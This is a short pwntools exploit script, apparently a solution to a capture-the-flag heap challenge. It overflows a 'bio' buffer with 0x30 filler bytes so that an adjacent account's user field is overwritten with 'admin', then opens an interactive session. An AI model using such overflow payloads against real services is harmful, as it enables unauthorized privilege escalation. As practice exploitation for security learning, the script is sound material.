#!/usr/bin/env python3
from pwn import *

HOST = "warmup-baby-heap.challenges.bsides.shellmates.club"
PORT = 12003

def start():
    if args.LOCAL:
        return process("./main")
    return remote(HOST, PORT)

io = start()

# Overflow bio chunk (usable 0x28) + 8 bytes of acc chunk header
# acc->user is at offset 0x30 from bio
payload = b"A" * 0x30 + b"admin\x00"

io.recvuntil(b"Bio: ")
io.send(payload)

io.interactive()